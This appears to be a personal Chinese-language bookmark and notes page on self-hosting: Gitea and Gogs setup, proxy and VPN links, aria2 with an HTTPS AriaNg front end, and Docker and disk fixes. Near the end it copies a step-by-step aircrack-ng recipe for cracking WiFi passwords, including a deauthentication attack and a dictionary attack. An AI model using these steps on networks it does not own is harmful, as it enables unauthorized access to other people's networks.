![](https://ss1.bdstatic.com/70cFuXSh_Q1YnxGkpoWK1HF6hhy/it/u=1198623237,413278424&fm=26&gp=0.jpg)




# v2ray惨痛教训分析

https://www.jianshu.com/p/ec5ec647bc27


https://github.com/zlkbdotnet/zfaka/releases


开源把 
http://www.kaiyuanba.cn/list/67-1.htm

paddleOCR
https://github.com/PaddlePaddle/PaddleOCR/blob/develop/doc/doc_ch/installation.md

git服务器搭建之Centos7安装Gogs详细版
https://www.jianshu.com/p/c36c84d16783


任务分类： 全部 物联网 机器人 电子设备 嵌入式 PCBA
https://task.epwk.com/znyj/


详解宝塔Linux面板FTP无法连接的解决办法
https://www.jb51.net/article/189190.htm


Centos7下GOGs安装以及简介
https://www.jianshu.com/p/5686a2d768f8


从Docker安装
https://docs.gitea.io/zh-cn/linux-service/


## 使用gitea搭建Git服务
https://blog.csdn.net/qq_31708763/article/details/107006443?utm_medium=distribute.pc_aggpage_search_result.none-task-blog-2~all~first_rank_v2~rank_v25-1-107006443.nonecase&utm_term=gitea%E4%B8%8Egogs%E5%AF%B9%E6%AF%94


使用 SSH 连接到 GitHub（gitea）
https://www.jianshu.com/p/1237bd19de46
https://www.cnblogs.com/skymyyang/p/13579579.html


## gitea宝塔插件 GiteaForBt 宝塔git社区服务器插件比gitlab更轻量的gitea插件

##  Sentris 白菜价VPS + KcpTun加速，科学上网不求人
https://www.sheyilin.com/2016/02/sentris_vps/


## 在 Oracle Cloud 搭建終身免費 VPN 服務
https://www.jkg.tw/p3163/


# 内网穿透系列

## 内网穿透系列——WireGuard (快速, 安全的下一代隧道程序)

http://www.senra.me/tag/%e5%86%85%e7%bd%91%e7%a9%bf%e9%80%8f/





# CENTOS7宝塔下安装aria2和AriaNg添加HTTPS访问支持
https://www.zhanghaitao.com/899.html



首先你安装得有一台安装了CENTOS7的KVM架构的vps，安装宝塔完毕。

首先安装ARIA2，这个我们直接用某大佬的一键脚本吧：

    wget -N --no-check-certificate https://raw.githubusercontent.com/ToyoDAdoubiBackup/doubi/master/aria2.sh && chmod +x aria2.sh && bash aria2.sh

安装完毕后，会展示出你的服务器地址，你的NPC访问密码，端口和默认下载目录。
宝塔里面创建站点，比如创建aria2.zhanghaitao.com(如果你懒得折腾，而且也愿意用安全的HTTPS走你的数据，你直接用我搭建的AriaNg前端访问即可，后面都不用看了，填写你的ARIA2配置信息即可，反正这个只有你自己填写好你的NPC密码，服务器地址，端口等信息后才可以用，而且服务端不会有任何记录）
为了自己的数据传输安全，在宝塔后台申请Let's Encrypt的证书，这个简单，只要你的域名提前做好解析，填写好邮箱，很快就可以申请成功。
去宝塔的后台界面远程下载AriaNg，下载地址：

    https://github.com/mayswind/AriaNg/releases/download/1.1.4/AriaNg-1.1.4.zip

当然如果你看到这篇笔记晚于2019年12月，你也可以去AriaNg发布页去寻找最新版本。
下载完成后，宝塔后台就可以解压缩，解压缩到根目录。
现在问题来了，你用你创建好的domain.zhanghaitao.com在浏览器里访问，填写我们前面安装aria2的NPC密码后依然显示未连接。原因？就是因为我们需要更改ARIA2的配置文件。

    vi /root/.aria2/aria2.conf

找到

    #是否启用RPC服务的SSL/TLS加密
    #rpc-secure=true
    #申请的域名crt证书文件路径，自行修改
    #rpc-certificate=/root/xxx.crt
    ##申请的域名key证书文件路径，自行修改
    #rpc-private-key=/root/xxx.key

首先把上述三行的注释去掉，开启HTTPS访问支持，关键是下面两个证书文件路径，哪里找，其实你的站点配置信息里面有，如果你的宝塔安装的是nginx，在你的站点nginx配置文件中包含路径。进入宝塔后台，站点设置里面找到nginx配置：
找到：

    ssl_certificate /www/server/panel/vhost/cert/aria2.zhanghaitao.com/fullchain.pem;
    ssl_certificate_key /www/server/panel/vhost/cert/aria2.zhanghaitao.com/privkey.pem

先别急，你如果直接填写这两个文件地址不会成功，我在这里耽误了3个小时才折腾完毕，记得谢我。需要把privkey.pem用openssl转换一下，进入这个目录：

    cd /www/server/panel/vhost/cert/aria2.zhanghaitao.com/
    openssl rsa -in privkey.pem -out privkey.key

转换完成后，你得到了privkey.key这个文件(请注意，如果你的SSL用的免费服务比如3个月到期后需要续签的，你需要到期后删除这个privkey.key重复这个过程，然后重新启动ARIA2）：

    vi /root/.aria2/aria2.conf

编辑为：

    # 启用加密后 RPC 服务需要使用 https 或者 wss 协议连接
    rpc-secure=true
    # 在 RPC 服务中启用 SSL/TLS 加密时的证书文件(.pem/.crt)
    rpc-certificate=/www/server/panel/vhost/cert/aria2.zhanghaitao.com/fullchain.pem
    # 在 RPC 服务中启用 SSL/TLS 加密时的私钥文件(.key)
    rpc-private-key=/www/server/panel/vhost/cert/aria2.zhanghaitao.com/privkey.key

重新启动ARIA2

    service aria2 restart

再访问你的AriaNg你会发现连接成功，尽情享受吧：）



# CentOS 安装 Aira2 和 Web 管理工具 

https://liqiang.io/post/instlal-aria2-in-centos-and-web-admin-f97d068e


0. 概述

在平时使用中，总是会遇到一些需要 BT 下载的情况，在 Windows/Mac 下工具就很多了，Linux 下也有两款比较流行的，本文就介绍其中一种 Aria2 的安装以及可视化管理工具。

如果你想快速使用的话，可以直接用 Docker 运行一个，忽略后面的操作：

[root@liqiang.io]# docker run --rm -v /tmp:/data -p 6800:6800 -p 9100:8080 --name="webui-aria2" lukelau/webui-aria2

然后直接访问 http://localhost:9100 就可以了。如果你想了解本地安装的过程的话，可以看下后面。
1. 安装

安装 Aria2 是非常简单的事情，你只需要添加 EPEL 源就可以了，这个在我之前的博客中已经介绍过非常多次了，这是一个非常有用的源，你可以常备：

[root@liqiang.io]# yum install -y epel-release
[root@liqiang.io]# yum install -y aria2

然后确认下已经安装完毕：

[root@liqiang.io]# aria2c --version
aria2 version 1.34.0
Copyright (C) 2006, 2017 Tatsuhiro Tsujikawa
.. ...

OK，这样就可以了，表示安装正常了。
2. 启动 Aria2 服务器

要想继续接下来的客户端，那么你需要启动一个服务器让 Web UI 可以管理，简单得启动服务器你可以这么操作：

[root@liqiang.io]# aria2c --enable-rpc --rpc-listen-all

但是，我习惯性地喜欢添加一个 Systemd 的 Service 来管理：

[root@liqiang.io]# cat /usr/lib/systemd/system/aria.service 
[Unit]
Description=The nginx HTTP and reverse proxy server
After=network.target

[Service]
ExecStart=/usr/bin/aria2c --enable-rpc --rpc-listen-all
ExecReload=/bin/kill -s HUP $MAINPID

[Install]
WantedBy=multi-user.target

3. 启动 Web UI

在当前比较受欢迎的 Web UI 主要有两个，一个是 WebUI-Aria2，另外一个是：AriaNG，你可以根据个人喜好选择，我这里选择的是 WebUI，然后直接用 Docker 运行。

你可以根据自己的情况编译自己的 Docker，如果懒也可以直接使用我编译的：

[root@liqiang.io]# docker run --rm -v /mnt/win-disk3:/data -p 6800:6800 -p 9100:8080 --name="webui-aria2" lukelau/webui-aria2

如果你不想使用 Docker，那么你需要将项目拷贝下来，然后再运行：

[root@liqiang.io]# git clone https://github.com/ziahamza/webui-aria2.git
[root@liqiang.io]# node node-server.js

4. 使用 WebUI

接下来就可以使用 Web UI 进行操作，下载和管理文件了。


# 【Docker】/usr/bin/docker-current: Cannot connect to the Docker daemon at unix

https://blog.csdn.net/imliuqun123/article/details/95212714

解决办法：

/lib/systemd/system/docker.service文件（确保万无一失，先备份一份）
 

原文件部分内容：
其他参数不变，重启docker

systemctl daemon-reload

systemctl restart docker.service

完成后，查看是否启动正常，并且可以看到版本信息

[root@docker system]# docker version


# AriaNG——高颜值的Aria2 WebUI
http://www.senra.me/ariang-a-beautiful-aria2-webui-front-end/


# aircrack-ng win教程
https://blog.csdn.net/jehuyang/article/details/105194157

# Aircrack-ng破解无线WIFI密码
https://blog.csdn.net/qq_36119192/article/details/84254622?utm_medium=distribute.pc_relevant.none-task-blog-title-4&spm=1001.2101.3001.4242

破解无线wifi可以分为以下几步：

查看网卡名字：iwconfig

设置网卡为监听模式：airmon-ng  start wlan0

扫描附近的WIFI：airodump-ng  wlan0mon

选定一个路由器，并监听其流量：airodump-ng -w tplink -c 11 --bssid BC:46:99:3D:66:D6 wlan0mon

选定连接的一个客户端，进行攻击：aireplay-ng -0 50 -a BC:46:99:3D:66:D6 -c A0:AF:BD:D8:E6:31  wlan0mon

对抓取到的cap包进行暴力破解：aircrack-ng  -w  password.txt  -b BC:46:99:3D:66:D6 tplink-01.cap 

查看无线网卡名字：iwconfig   或者  ifconfig  -a   都可以


#  使用Aircrack-ng进行wifi渗透

https://www.jianshu.com/p/fd16236057df


#清理 centos 
   CentOS删除文件后没有释放空间
   https://blog.csdn.net/TiaoZhanJi_Xian/article/details/52776140
   [root@ticketb ~]# df -h

   [root@ticketb ~]# du -h --max-depth=1  /home

   Linux 系统（Centos版本）磁盘空间占满的解决办法。
   https://www.cnblogs.com/byx1024/p/12243763.html
 